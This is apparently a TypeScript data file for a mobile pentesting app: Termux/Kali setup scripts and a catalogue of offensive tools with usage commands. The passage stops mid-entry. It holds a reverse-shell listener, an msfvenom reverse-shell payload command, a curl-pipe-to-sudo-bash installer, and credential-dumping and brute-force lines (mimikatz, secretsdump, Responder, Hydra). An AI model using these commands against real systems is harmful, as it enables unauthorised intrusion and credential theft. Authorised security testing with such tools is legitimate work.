export type ToolCategory = {
  id: string;
  name: string;
  icon: string;
  color: string;
  description: string;
  tools: Tool[];
};

export type Tool = {
  id: string;
  name: string;
  description: string;
  installCmd: string;
  usageCmd?: string;
  tags: string[];
  noRoot?: boolean;
};

export type ScriptSection = {
  id: string;
  title: string;
  description: string;
  commands: ScriptCommand[];
};

export type ScriptCommand = {
  id: string;
  label: string;
  command: string;
  note?: string;
};

export type CheatSection = {
  id: string;
  title: string;
  icon: string;
  color: string;
  items: CheatItem[];
};

export type CheatItem = {
  id: string;
  label: string;
  command: string;
  note?: string;
};

export type CTFResource = {
  id: string;
  name: string;
  description: string;
  url: string;
  difficulty: string;
  color: string;
  icon: string;
};

export type PayloadTemplate = {
  id: string;
  name: string;
  description: string;
  template: (ip: string, port: string) => string;
  language: string;
  color: string;
};

// ─────────────────────────────────────────────
// SCRIPTS
// ─────────────────────────────────────────────

export const SETUP_SCRIPT = `#!/bin/bash
# NetHunter No-Root Setup Script for Termius
# Installs Kali Linux proot environment on Android (no root required)
# Compatible with: Termius on Samsung A17 / Android 16

set -e

echo "[*] NetHunter No-Root Installer"
echo "[*] Starting Kali proot environment setup..."

pkg update -y && pkg upgrade -y

pkg install -y proot-distro wget curl git openssh python3

echo "[*] Installing Kali Linux (proot)..."
proot-distro install kali

cat > $HOME/kali.sh << 'EOF'
#!/bin/bash
proot-distro login kali -- /bin/bash
EOF
chmod +x $HOME/kali.sh

echo "[+] Installation complete!"
echo "[*] Run: bash ~/kali.sh"
`;

export const KALI_TOOL_INSTALLER = `#!/bin/bash
# Run this INSIDE the Kali proot environment
# Usage: bash tool-installer.sh

export DEBIAN_FRONTEND=noninteractive

echo "[*] Updating Kali repositories..."
apt update -y

echo "[*] Installing core tools..."
apt install -y \\
  nmap masscan netcat-openbsd curl wget git \\
  python3 python3-pip python3-venv \\
  hydra sqlmap nikto wpscan \\
  whois dnsutils dnsrecon \\
  tcpdump socat proxychains4 \\
  dirb gobuster feroxbuster \\
  john hashcat medusa \\
  metasploit-framework searchsploit exploitdb \\
  aircrack-ng reaver pixiewps \\
  enum4linux smbclient \\
  ncrack wordlists seclists dirbuster \\
  fierce maltego \\
  burpsuite

echo "[+] Core tools installed successfully!"
echo "[*] Run: gunzip /usr/share/wordlists/rockyou.txt.gz"
`;

export const SSH_TERMIUS_SCRIPT = `#!/bin/bash
# Setup SSH server in Termux for Termius connection
# Run this in Termux (NOT inside Kali proot)

pkg install openssh -y

echo "[*] Generating SSH keys..."
ssh-keygen -A

echo ""
echo "[*] Set your SSH password:"
passwd

echo ""
echo "[*] Starting SSH server on port 8022..."
sshd

echo ""
echo "[+] SSH server running!"
echo "[*] Your device IP addresses:"
ifconfig | grep 'inet ' | grep -v '127.0.0.1'
echo ""
echo "[*] Termius connection details:"
echo "    Host: (your IP above)"
echo "    Port: 8022"
echo "    Username: $(whoami)"
echo "    Password: (what you set above)"
`;

export const REVERSE_SHELL_SETUP = `#!/bin/bash
# Reverse shell listener setup
# Run inside Kali proot
# Replace PORT with your desired listening port

LPORT=4444

echo "[*] Starting netcat listener on port $LPORT..."
echo "[*] Waiting for incoming connection..."
echo ""
nc -lvnp $LPORT
`;

export const AUTO_UPDATE_SCRIPT = `#!/bin/bash
# Auto-update all Kali tools
# Run inside Kali proot

export DEBIAN_FRONTEND=noninteractive

echo "[*] Updating Kali Linux..."
apt update -y
apt upgrade -y
apt autoremove -y
apt autoclean

echo "[*] Updating pip packages..."
pip3 install --upgrade pip 2>/dev/null || true

echo "[+] Update complete!"
date
`;

export const WORDLIST_DOWNLOADER = `#!/bin/bash
# Download and extract essential wordlists
# Run inside Kali proot

echo "[*] Installing wordlists package..."
apt install -y wordlists seclists

echo "[*] Extracting rockyou.txt..."
if [ -f /usr/share/wordlists/rockyou.txt.gz ]; then
  gunzip -f /usr/share/wordlists/rockyou.txt.gz
  echo "[+] rockyou.txt extracted to /usr/share/wordlists/"
fi

echo ""
echo "[+] Available wordlists:"
ls /usr/share/wordlists/
echo ""
echo "[+] SecLists location:"
ls /usr/share/seclists/ 2>/dev/null || echo "Run: apt install seclists"
`;

export const PROXYCHAINS_CONFIG = `#!/bin/bash
# Configure ProxyChains for anonymous scanning
# Run inside Kali proot

cat > /etc/proxychains4.conf << 'EOF'
# ProxyChains configuration
# Supports SOCKS4, SOCKS5, HTTP CONNECT proxies

strict_chain
proxy_dns
remote_dns_subnet 224
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
# Add your proxies here:
# socks5 127.0.0.1 9050  <- Tor
# http   proxy.example.com 8080
socks4 127.0.0.1 9050
EOF

echo "[+] ProxyChains configured!"
echo "[*] Usage: proxychains4 nmap <target>"
echo "[*] For Tor: apt install tor && service tor start"
`;

export const PORT_FORWARD_SCRIPT = `#!/bin/bash
# SSH port forwarding and tunneling
# Run in Termux

# Local port forward: access remote service locally
# ssh -L local_port:remote_host:remote_port user@ssh_server

# Dynamic SOCKS proxy via SSH (Tor-like)
# ssh -D 9050 -N user@ssh_server

# Remote port forward: expose local service
# ssh -R remote_port:localhost:local_port user@ssh_server

echo "[*] Example: Local tunnel to remote MySQL"
echo "ssh -L 3307:127.0.0.1:3306 user@target -N -f"
echo ""
echo "[*] Example: SOCKS proxy (use with ProxyChains)"
echo "ssh -D 9050 -N -f user@ssh_server"
echo ""
echo "[*] Example: Expose local nc listener to internet"
echo "ssh -R 4444:127.0.0.1:4444 user@vps -N -f"
`;

// ─────────────────────────────────────────────
// SETUP STEPS
// ─────────────────────────────────────────────

export const SETUP_STEPS: ScriptSection[] = [
  {
    id: "step1",
    title: "1. Install Termux",
    description: "Download Termux from F-Droid only. The Google Play version is outdated and incompatible with modern packages.",
    commands: [
      {
        id: "s1c1",
        label: "Update Termux packages",
        command: "pkg update -y && pkg upgrade -y",
        note: "Run this first after installing Termux",
      },
      {
        id: "s1c2",
        label: "Install proot-distro & essentials",
        command: "pkg install -y proot-distro wget curl git openssh python3",
        note: "Required to run Kali in a container",
      },
    ],
  },
  {
    id: "step2",
    title: "2. Install Kali Linux",
    description: "Install Kali Linux in a proot container — no root needed.",
    commands: [
      {
        id: "s2c1",
        label: "Install Kali via proot-distro",
        command: "proot-distro install kali",
        note: "Downloads ~500MB. May take several minutes on mobile data",
      },
      {
        id: "s2c2",
        label: "Create launch shortcut",
        command: "echo 'proot-distro login kali -- /bin/bash' > ~/kali.sh && chmod +x ~/kali.sh",
      },
      {
        id: "s2c3",
        label: "Enter Kali environment",
        command: "bash ~/kali.sh",
        note: "You're now inside Kali Linux",
      },
    ],
  },
  {
    id: "step3",
    title: "3. Setup Kali (inside Kali)",
    description: "Run after entering the Kali proot environment.",
    commands: [
      {
        id: "s3c1",
        label: "Update repositories",
        command: "apt update -y && apt upgrade -y",
      },
      {
        id: "s3c2",
        label: "Install core tools",
        command: "apt install -y nmap netcat-openbsd curl wget git python3 python3-pip hydra sqlmap nikto dnsutils",
      },
      {
        id: "s3c3",
        label: "Install Metasploit",
        command: "apt install -y metasploit-framework",
        note: "Large download ~1GB. Requires good WiFi",
      },
      {
        id: "s3c4",
        label: "Extract rockyou wordlist",
        command: "apt install -y wordlists && gunzip /usr/share/wordlists/rockyou.txt.gz",
      },
    ],
  },
  {
    id: "step4",
    title: "4. Connect via Termius",
    description: "Set up SSH so you can connect from Termius for a better experience with split panes and saved sessions.",
    commands: [
      {
        id: "s4c1",
        label: "Install SSH in Termux",
        command: "pkg install openssh -y",
      },
      {
        id: "s4c2",
        label: "Set password",
        command: "passwd",
        note: "This is the password you'll use in Termius",
      },
      {
        id: "s4c3",
        label: "Start SSH server",
        command: "sshd",
        note: "Default port is 8022",
      },
      {
        id: "s4c4",
        label: "Get your device IP",
        command: "ifconfig | grep 'inet ' | grep -v '127.0.0.1'",
        note: "Use this IP in Termius with port 8022",
      },
    ],
  },
  {
    id: "step5",
    title: "5. Termius Setup Tips",
    description: "Get the most out of Termius on your Samsung A17.",
    commands: [
      {
        id: "s5c1",
        label: "Keep SSH alive in Termius",
        command: "echo 'ServerAliveInterval 60' >> ~/.ssh/config",
        note: "Prevents disconnection from Samsung battery optimization",
      },
      {
        id: "s5c2",
        label: "Add Kali alias in Termux",
        command: "echo 'alias kali=\"proot-distro login kali\"' >> ~/.bashrc && source ~/.bashrc",
        note: "Now just type: kali",
      },
      {
        id: "s5c3",
        label: "Save session in Termius",
        command: "ssh -p 8022 $(whoami)@$(ifconfig | grep 'inet ' | grep -v '127.0.0.1' | awk '{print $2}' | head -1)",
        note: "Copy the full command into Termius new host",
      },
    ],
  },
];

// ─────────────────────────────────────────────
// TOOL CATEGORIES
// ─────────────────────────────────────────────

export const TOOL_CATEGORIES: ToolCategory[] = [
  {
    id: "recon",
    name: "Reconnaissance",
    icon: "search",
    color: "#39FF14",
    description: "Information gathering and network mapping",
    tools: [
      {
        id: "nmap",
        name: "Nmap",
        description: "Network scanner, host discovery, port scanning and service detection",
        installCmd: "apt install -y nmap",
        usageCmd: "nmap -sV -sC -p- <target>",
        tags: ["network", "scanning", "ports"],
        noRoot: true,
      },
      {
        id: "masscan",
        name: "Masscan",
        description: "Fast TCP port scanner — scans the internet in minutes",
        installCmd: "apt install -y masscan",
        usageCmd: "masscan -p1-65535 <target> --rate=1000",
        tags: ["network", "scanning", "fast"],
        noRoot: true,
      },
      {
        id: "theharvester",
        name: "theHarvester",
        description: "Email, subdomain, host, and OSINT information gathering",
        installCmd: "apt install -y theharvester",
        usageCmd: "theHarvester -d <domain> -b all",
        tags: ["osint", "email", "domain"],
        noRoot: true,
      },
      {
        id: "whois",
        name: "Whois",
        description: "Domain WHOIS lookup for registration and ownership info",
        installCmd: "apt install -y whois",
        usageCmd: "whois <domain>",
        tags: ["dns", "domain", "osint"],
        noRoot: true,
      },
      {
        id: "dnsrecon",
        name: "DNSRecon",
        description: "Advanced DNS enumeration and zone transfer testing",
        installCmd: "apt install -y dnsrecon",
        usageCmd: "dnsrecon -d <domain> -t std",
        tags: ["dns", "enumeration"],
        noRoot: true,
      },
      {
        id: "dnsenum",
        name: "DNSenum",
        description: "DNS enumeration — subdomains, MX, zone transfers",
        installCmd: "apt install -y dnsenum",
        usageCmd: "dnsenum <domain>",
        tags: ["dns", "subdomain"],
        noRoot: true,
      },
      {
        id: "fierce",
        name: "Fierce",
        description: "Domain scanner for locating non-contiguous IP space and hostnames",
        installCmd: "apt install -y fierce",
        usageCmd: "fierce --domain <domain>",
        tags: ["dns", "recon", "domain"],
        noRoot: true,
      },
      {
        id: "subfinder",
        name: "Subfinder",
        description: "Fast passive subdomain enumeration tool",
        installCmd: "apt install -y subfinder",
        usageCmd: "subfinder -d <domain>",
        tags: ["subdomain", "passive", "osint"],
        noRoot: true,
      },
      {
        id: "amass",
        name: "Amass",
        description: "In-depth attack surface mapping and asset discovery",
        installCmd: "apt install -y amass",
        usageCmd: "amass enum -d <domain>",
        tags: ["subdomain", "osint", "mapping"],
        noRoot: true,
      },
    ],
  },
  {
    id: "web",
    name: "Web Testing",
    icon: "globe",
    color: "#00BFFF",
    description: "Web application security testing and fuzzing",
    tools: [
      {
        id: "sqlmap",
        name: "SQLMap",
        description: "Automatic SQL injection and database takeover tool",
        installCmd: "apt install -y sqlmap",
        usageCmd: "sqlmap -u 'http://target/page?id=1' --dbs",
        tags: ["sql", "injection", "web"],
        noRoot: true,
      },
      {
        id: "nikto",
        name: "Nikto",
        description: "Web server vulnerability and misconfiguration scanner",
        installCmd: "apt install -y nikto",
        usageCmd: "nikto -h <target>",
        tags: ["web", "scanner", "vulnerabilities"],
        noRoot: true,
      },
      {
        id: "gobuster",
        name: "Gobuster",
        description: "Directory, file, and DNS brute-force tool",
        installCmd: "apt install -y gobuster",
        usageCmd: "gobuster dir -u http://<target> -w /usr/share/wordlists/dirb/common.txt",
        tags: ["fuzzing", "directories", "web"],
        noRoot: true,
      },
      {
        id: "feroxbuster",
        name: "Feroxbuster",
        description: "Fast recursive content discovery tool",
        installCmd: "apt install -y feroxbuster",
        usageCmd: "feroxbuster -u http://<target> -w /usr/share/seclists/Discovery/Web-Content/common.txt",
        tags: ["fuzzing", "recursive", "web"],
        noRoot: true,
      },
      {
        id: "dirb",
        name: "Dirb",
        description: "Web content scanner using wordlists",
        installCmd: "apt install -y dirb",
        usageCmd: "dirb http://<target>/",
        tags: ["fuzzing", "directories", "web"],
        noRoot: true,
      },
      {
        id: "wpscan",
        name: "WPScan",
        description: "WordPress security scanner — themes, plugins, users",
        installCmd: "apt install -y wpscan",
        usageCmd: "wpscan --url http://<target> --enumerate u",
        tags: ["wordpress", "cms", "web"],
        noRoot: true,
      },
      {
        id: "ffuf",
        name: "FFUF",
        description: "Fast web fuzzer — directories, parameters, virtual hosts",
        installCmd: "apt install -y ffuf",
        usageCmd: "ffuf -w wordlist.txt -u http://<target>/FUZZ",
        tags: ["fuzzing", "web", "vhost"],
        noRoot: true,
      },
      {
        id: "burpsuite",
        name: "Burp Suite",
        description: "HTTP intercept proxy for web app testing",
        installCmd: "apt install -y burpsuite",
        usageCmd: "burpsuite &",
        tags: ["proxy", "intercept", "web"],
        noRoot: true,
      },
      {
        id: "whatweb",
        name: "WhatWeb",
        description: "Web technology fingerprinting tool",
        installCmd: "apt install -y whatweb",
        usageCmd: "whatweb <target>",
        tags: ["fingerprint", "web", "cms"],
        noRoot: true,
      },
      {
        id: "wafw00f",
        name: "WafW00f",
        description: "Web Application Firewall (WAF) detection tool",
        installCmd: "pip3 install wafw00f",
        usageCmd: "wafw00f <target>",
        tags: ["waf", "fingerprint", "web"],
        noRoot: true,
      },
    ],
  },
  {
    id: "password",
    name: "Password Attacks",
    icon: "lock",
    color: "#FF6B6B",
    description: "Password cracking, hash analysis, and brute-force",
    tools: [
      {
        id: "hydra",
        name: "Hydra",
        description: "Network login brute-force — SSH, FTP, HTTP, RDP and more",
        installCmd: "apt install -y hydra",
        usageCmd: "hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://<target>",
        tags: ["brute-force", "login", "network"],
        noRoot: true,
      },
      {
        id: "john",
        name: "John the Ripper",
        description: "Password hash cracker with many attack modes",
        installCmd: "apt install -y john",
        usageCmd: "john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt",
        tags: ["cracking", "hash", "password"],
        noRoot: true,
      },
      {
        id: "hashcat",
        name: "Hashcat",
        description: "Advanced password recovery using CPU/GPU",
        installCmd: "apt install -y hashcat",
        usageCmd: "hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt",
        tags: ["cracking", "gpu", "hash"],
        noRoot: true,
      },
      {
        id: "medusa",
        name: "Medusa",
        description: "Fast, parallel, modular network login brute-forcer",
        installCmd: "apt install -y medusa",
        usageCmd: "medusa -h <target> -u admin -P passwords.txt -M ssh",
        tags: ["brute-force", "parallel", "network"],
        noRoot: true,
      },
      {
        id: "ncrack",
        name: "Ncrack",
        description: "High-speed network authentication cracker by Nmap team",
        installCmd: "apt install -y ncrack",
        usageCmd: "ncrack -p 22 --user root -P passwords.txt <target>",
        tags: ["brute-force", "network", "nmap"],
        noRoot: true,
      },
      {
        id: "hashid",
        name: "HashID",
        description: "Identify hash types from strings",
        installCmd: "pip3 install hashid",
        usageCmd: "hashid <hash>",
        tags: ["hash", "identify", "analysis"],
        noRoot: true,
      },
      {
        id: "crunch",
        name: "Crunch",
        description: "Custom wordlist generator with pattern support",
        installCmd: "apt install -y crunch",
        usageCmd: "crunch 6 8 abcdefghijklmnopqrstuvwxyz0123456789 -o wordlist.txt",
        tags: ["wordlist", "generate", "custom"],
        noRoot: true,
      },
    ],
  },
  {
    id: "network",
    name: "Network Tools",
    icon: "wifi",
    color: "#FFD700",
    description: "Network analysis, interception, and pivoting",
    tools: [
      {
        id: "netcat",
        name: "Netcat",
        description: "TCP/UDP Swiss army knife — listeners, shells, file transfers",
        installCmd: "apt install -y netcat-openbsd",
        usageCmd: "nc -lvnp 4444",
        tags: ["network", "shell", "listener"],
        noRoot: true,
      },
      {
        id: "tcpdump",
        name: "TCPDump",
        description: "Command-line packet analyzer",
        installCmd: "apt install -y tcpdump",
        usageCmd: "tcpdump -i eth0 -w capture.pcap",
        tags: ["packets", "capture", "network"],
        noRoot: true,
      },
      {
        id: "socat",
        name: "Socat",
        description: "Multipurpose relay — port forward, tunnels, shells",
        installCmd: "apt install -y socat",
        usageCmd: "socat TCP-LISTEN:8080,fork TCP:<target>:80",
        tags: ["relay", "pivot", "network"],
        noRoot: true,
      },
      {
        id: "proxychains",
        name: "ProxyChains",
        description: "Route any TCP traffic through proxy chains or Tor",
        installCmd: "apt install -y proxychains4",
        usageCmd: "proxychains4 nmap <target>",
        tags: ["proxy", "anonymity", "network"],
        noRoot: true,
      },
      {
        id: "smbclient",
        name: "SMBClient",
        description: "Connect to SMB/Samba shares — Windows file sharing",
        installCmd: "apt install -y smbclient",
        usageCmd: "smbclient //<target>/share -U user",
        tags: ["smb", "windows", "file-share"],
        noRoot: true,
      },
      {
        id: "curl",
        name: "cURL",
        description: "HTTP/S requests, API testing, file downloads",
        installCmd: "apt install -y curl",
        usageCmd: "curl -v -X POST -d 'param=value' http://<target>/endpoint",
        tags: ["http", "api", "requests"],
        noRoot: true,
      },
      {
        id: "netdiscover",
        name: "Netdiscover",
        description: "Active/passive ARP network scanner",
        installCmd: "apt install -y netdiscover",
        usageCmd: "netdiscover -r 192.168.1.0/24",
        tags: ["arp", "discovery", "network"],
        noRoot: true,
      },
      {
        id: "stunnel",
        name: "Stunnel",
        description: "TLS/SSL tunnel for non-SSL services",
        installCmd: "apt install -y stunnel4",
        usageCmd: "stunnel /etc/stunnel/stunnel.conf",
        tags: ["tls", "tunnel", "ssl"],
        noRoot: true,
      },
    ],
  },
  {
    id: "wireless",
    name: "Wireless",
    icon: "radio",
    color: "#FF8C00",
    description: "WiFi and Bluetooth security testing",
    tools: [
      {
        id: "aircrack",
        name: "Aircrack-ng",
        description: "WEP/WPA/WPA2 key cracking from captured handshakes",
        installCmd: "apt install -y aircrack-ng",
        usageCmd: "aircrack-ng -w /usr/share/wordlists/rockyou.txt capture.cap",
        tags: ["wifi", "wpa", "cracking"],
        noRoot: true,
      },
      {
        id: "reaver",
        name: "Reaver",
        description: "WPS PIN brute-force attack tool",
        installCmd: "apt install -y reaver",
        usageCmd: "reaver -i wlan0 -b <BSSID> -vv",
        tags: ["wps", "wifi", "brute-force"],
        noRoot: false,
      },
      {
        id: "pixiewps",
        name: "PixieWPS",
        description: "Offline WPS PIN attack (Pixie Dust attack)",
        installCmd: "apt install -y pixiewps",
        usageCmd: "pixiewps -e <PKE> -r <PKR> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce>",
        tags: ["wps", "pixiedust", "offline"],
        noRoot: false,
      },
      {
        id: "bettercap",
        name: "Bettercap",
        description: "Full-featured network attack and monitoring framework",
        installCmd: "apt install -y bettercap",
        usageCmd: "bettercap -iface eth0",
        tags: ["mitm", "network", "monitoring"],
        noRoot: false,
      },
    ],
  },
  {
    id: "exploitation",
    name: "Exploitation",
    icon: "zap",
    color: "#FF4500",
    description: "Vulnerability exploitation and post-exploitation",
    tools: [
      {
        id: "metasploit",
        name: "Metasploit",
        description: "World's most used penetration testing framework",
        installCmd: "apt install -y metasploit-framework",
        usageCmd: "msfconsole",
        tags: ["exploit", "framework", "payloads"],
        noRoot: true,
      },
      {
        id: "searchsploit",
        name: "SearchSploit",
        description: "Offline search for Exploit-DB — find CVEs and PoCs",
        installCmd: "apt install -y exploitdb",
        usageCmd: "searchsploit <service> <version>",
        tags: ["exploit", "cve", "database"],
        noRoot: true,
      },
      {
        id: "msfvenom",
        name: "MSFVenom",
        description: "Generate payloads — reverse shells, stagers, encoders",
        installCmd: "apt install -y metasploit-framework",
        usageCmd: "msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f elf > shell.elf",
        tags: ["payload", "reverse-shell", "meterpreter"],
        noRoot: true,
      },
      {
        id: "crackmapexec",
        name: "CrackMapExec",
        description: "Post-exploitation tool for Active Directory environments",
        installCmd: "apt install -y crackmapexec",
        usageCmd: "crackmapexec smb <target> -u user -p password",
        tags: ["active-directory", "post-exploit", "smb"],
        noRoot: true,
      },
      {
        id: "impacket",
        name: "Impacket",
        description: "Python scripts for Windows protocol exploitation",
        installCmd: "pip3 install impacket",
        usageCmd: "python3 /usr/share/doc/python3-impacket/examples/psexec.py user:pass@<target>",
        tags: ["windows", "active-directory", "python"],
        noRoot: true,
      },
    ],
  },
  {
    id: "enumeration",
    name: "Enumeration",
    icon: "list",
    color: "#9B59B6",
    description: "Service and OS enumeration",
    tools: [
      {
        id: "enum4linux",
        name: "Enum4linux",
        description: "Enumerate SMB shares, users, groups on Windows/Samba",
        installCmd: "apt install -y enum4linux",
        usageCmd: "enum4linux -a <target>",
        tags: ["smb", "windows", "users"],
        noRoot: true,
      },
      {
        id: "ldapsearch",
        name: "LDAP Search",
        description: "Query LDAP servers — AD users, groups, computers",
        installCmd: "apt install -y ldap-utils",
        usageCmd: "ldapsearch -x -h <target> -b 'dc=domain,dc=com'",
        tags: ["ldap", "active-directory", "users"],
        noRoot: true,
      },
      {
        id: "snmpwalk",
        name: "SNMP Walk",
        description: "Enumerate SNMP-enabled devices",
        installCmd: "apt install -y snmp",
        usageCmd: "snmpwalk -v2c -c public <target>",
        tags: ["snmp", "network", "enumerate"],
        noRoot: true,
      },
      {
        id: "linpeas",
        name: "LinPEAS",
        description: "Linux privilege escalation checker script",
        installCmd: "curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh -o linpeas.sh",
        usageCmd: "bash linpeas.sh",
        tags: ["privesc", "linux", "post-exploit"],
        noRoot: true,
      },
      {
        id: "winpeas",
        name: "WinPEAS",
        description: "Windows privilege escalation checker",
        installCmd: "curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEASx64.exe -o winpeas.exe",
        usageCmd: "winpeas.exe",
        tags: ["privesc", "windows", "post-exploit"],
        noRoot: true,
      },
    ],
  },
  {
    id: "wordlists",
    name: "Wordlists",
    icon: "database",
    color: "#20C997",
    description: "Essential wordlists for brute-force attacks",
    tools: [
      {
        id: "rockyou",
        name: "RockYou",
        description: "Classic 14M entry password wordlist — standard for CTFs",
        installCmd: "apt install -y wordlists && gunzip /usr/share/wordlists/rockyou.txt.gz",
        usageCmd: "/usr/share/wordlists/rockyou.txt",
        tags: ["passwords", "classic", "14M"],
        noRoot: true,
      },
      {
        id: "seclists",
        name: "SecLists",
        description: "Comprehensive security testing lists for all scenarios",
        installCmd: "apt install -y seclists",
        usageCmd: "/usr/share/seclists/",
        tags: ["comprehensive", "web", "dns"],
        noRoot: true,
      },
      {
        id: "dirbuster",
        name: "DirBuster Lists",
        description: "Directory and file brute-force wordlists",
        installCmd: "apt install -y dirbuster",
        usageCmd: "/usr/share/dirbuster/wordlists/",
        tags: ["directories", "web", "fuzzing"],
        noRoot: true,
      },
      {
        id: "crunch",
        name: "Crunch",
        description: "Generate custom wordlists with defined character sets and patterns",
        installCmd: "apt install -y crunch",
        usageCmd: "crunch 8 8 0123456789 -o nums.txt",
        tags: ["generate", "custom", "patterns"],
        noRoot: true,
      },
      {
        id: "cewl",
        name: "CeWL",
        description: "Custom wordlist generator that spiders target websites",
        installCmd: "apt install -y cewl",
        usageCmd: "cewl http://<target> -d 3 -m 5 -w wordlist.txt",
        tags: ["custom", "spider", "website"],
        noRoot: true,
      },
    ],
  },
  {
    id: "c2",
    name: "C2 Frameworks",
    icon: "cpu",
    color: "#BF5FFF",
    description: "Command & Control frameworks and post-exploitation tools",
    tools: [
      {
        id: "sliver",
        name: "Sliver",
        description: "BishopFox open-source cross-platform C2 framework — mTLS, WireGuard, HTTP/S, DNS implants",
        installCmd: "curl https://sliver.sh/install | sudo bash",
        usageCmd: "sliver-server",
        tags: ["c2", "implant", "open-source"],
        noRoot: true,
      },
      {
        id: "cobalt_strike",
        name: "Cobalt Strike",
        description: "Industry-standard commercial adversary simulation platform (requires license). Eval available at cobaltstrike.com",
        installCmd: "# Commercial license required — download from cobaltstrike.com\n# Trial: ./TeamServer <IP> <password> /path/to/c2.profile",
        usageCmd: "./TeamServer <IP> <password> && ./cobaltstrike",
        tags: ["c2", "commercial", "red-team"],
        noRoot: true,
      },
      {
        id: "empire",
        name: "Empire / Starkiller",
        description: "BC Security's PowerShell / Python post-exploitation framework with GUI (Starkiller)",
        installCmd: "apt install -y powershell-empire",
        usageCmd: "powershell-empire server && powershell-empire client",
        tags: ["c2", "powershell", "post-exploit"],
        noRoot: true,
      },
      {
        id: "havoc",
        name: "Havoc C2",
        description: "Modern open-source C2 framework with an advanced malleable profile system",
        installCmd: "git clone https://github.com/HavocFramework/Havoc && cd Havoc && make",
        usageCmd: "./havoc server --profile profiles/havoc.yaotl",
        tags: ["c2", "open-source", "malleable"],
        noRoot: true,
      },
      {
        id: "villain",
        name: "Villain",
        description: "Multi-session handler for bash and PowerShell reverse shells with sibling C2 support",
        installCmd: "git clone https://github.com/t3l3machus/Villain && pip3 install -r Villain/requirements.txt",
        usageCmd: "python3 Villain/Villain.py",
        tags: ["c2", "multi-session", "reverse-shell"],
        noRoot: true,
      },
      {
        id: "mimikatz",
        name: "Mimikatz",
        description: "Credential dumping — LSASS, NTLM hashes, Kerberos tickets, plaintext passwords",
        installCmd: "apt install -y mimikatz",
        usageCmd: "mimikatz # privilege::debug # sekurlsa::logonpasswords",
        tags: ["credentials", "windows", "lsass"],
        noRoot: false,
      },
      {
        id: "bloodhound",
        name: "BloodHound",
        description: "Attack path analysis for Active Directory — visualise domain privilege escalation routes",
        installCmd: "apt install -y bloodhound neo4j",
        usageCmd: "neo4j start && bloodhound",
        tags: ["active-directory", "graph", "privesc"],
        noRoot: true,
      },
      {
        id: "sharphound",
        name: "SharpHound",
        description: "BloodHound data collector — enumerates AD objects, sessions, ACLs",
        installCmd: "curl -L https://github.com/BloodHoundAD/SharpHound/releases/latest/download/SharpHound.exe -o SharpHound.exe",
        usageCmd: "./SharpHound.exe -c All --outputdirectory /tmp/",
        tags: ["active-directory", "bloodhound", "collector"],
        noRoot: true,
      },
      {
        id: "evil_winrm",
        name: "Evil-WinRM",
        description: "Full-featured WinRM shell — file upload/download, pass-the-hash, Kerberos auth",
        installCmd: "gem install evil-winrm",
        usageCmd: "evil-winrm -i <target> -u <user> -p <password>",
        tags: ["winrm", "windows", "shell"],
        noRoot: true,
      },
      {
        id: "chisel",
        name: "Chisel",
        description: "Fast TCP/UDP tunnel over HTTP — ideal for pivoting through firewalls",
        installCmd: "apt install -y chisel",
        usageCmd: "chisel server -p 8000 --reverse && chisel client <server>:8000 R:4444:127.0.0.1:4444",
        tags: ["tunnel", "pivot", "http"],
        noRoot: true,
      },
      {
        id: "ligolo_ng",
        name: "Ligolo-ng",
        description: "Advanced tunneling / pivoting tool using a TUN interface — faster than proxychains",
        installCmd: "curl -L https://github.com/nicocha30/ligolo-ng/releases/latest/download/proxy_linux_amd64 -o ligolo-proxy && chmod +x ligolo-proxy",
        usageCmd: "./ligolo-proxy -selfcert -laddr 0.0.0.0:11601",
        tags: ["tunnel", "pivot", "tun"],
        noRoot: true,
      },
      {
        id: "kerbrute",
        name: "Kerbrute",
        description: "Fast Kerberos pre-auth brute-force and user enumeration against domain controllers",
        installCmd: "curl -L https://github.com/ropnop/kerbrute/releases/latest/download/kerbrute_linux_amd64 -o kerbrute && chmod +x kerbrute",
        usageCmd: "./kerbrute userenum --dc <DC-IP> -d <domain> users.txt",
        tags: ["kerberos", "active-directory", "brute-force"],
        noRoot: true,
      },
      {
        id: "secretsdump",
        name: "secretsdump (Impacket)",
        description: "Remote SAM / NTDS dump — extract NTLM hashes from domain controllers without PSExec",
        installCmd: "pip3 install impacket",
        usageCmd: "python3 $(which secretsdump.py) <domain>/<user>:<pass>@<DC-IP>",
        tags: ["impacket", "hashes", "active-directory"],
        noRoot: true,
      },
      {
        id: "responder",
        name: "Responder",
        description: "LLMNR/NBT-NS/MDNS poisoner — capture NTLMv2 hashes from network broadcast",
        installCmd: "apt install -y responder",
        usageCmd: "responder -I eth0 -rdwv",
        tags: ["llmnr", "ntlm", "capture"],
        noRoot: false,
      },
    ],
  },
  {
    id: "cloud",
    name: "Cloud Security",
    icon: "cloud",
    color: "#00BFFF",
    description: "AWS, Azure, GCP enumeration and exploitation",
    tools: [
      {
        id: "pacu",
        name: "Pacu",
        description: "AWS exploitation framework — IAM privilege escalation, enumeration, persistence",
        installCmd: "pip3 install pacu",
        usageCmd: "pacu",
        tags: ["aws", "cloud", "iam"],
        noRoot: true,
      },
      {
        id: "aws_cli",
        name: "AWS CLI",
        description: "Official AWS CLI — enumerate S3, IAM, EC2, Lambda with stolen credentials",
        installCmd: "pip3 install awscli",
        usageCmd: "aws sts get-caller-identity",
        tags: ["aws", "cloud", "enum"],
        noRoot: true,
      },
      {
        id: "scoutsuite",
        name: "ScoutSuite",
        description: "Multi-cloud security audit — AWS, Azure, GCP misconfiguration checker",
        installCmd: "pip3 install scoutsuite",
        usageCmd: "scout aws",
        tags: ["audit", "cloud", "multi-cloud"],
        noRoot: true,
      },
      {
        id: "s3scanner",
        name: "S3Scanner",
        description: "Find open S3 buckets and dump their contents",
        installCmd: "pip3 install s3scanner",
        usageCmd: "s3scanner scan --bucket <bucket-name>",
        tags: ["s3", "aws", "bucket"],
        noRoot: true,
      },
      {
        id: "trufflehog",
        name: "TruffleHog",
        description: "Find leaked credentials and secrets in git repos and file systems",
        installCmd: "pip3 install trufflehog",
        usageCmd: "trufflehog git https://github.com/<org>/<repo>",
        tags: ["secrets", "git", "credentials"],
        noRoot: true,
      },
      {
        id: "gitleaks",
        name: "GitLeaks",
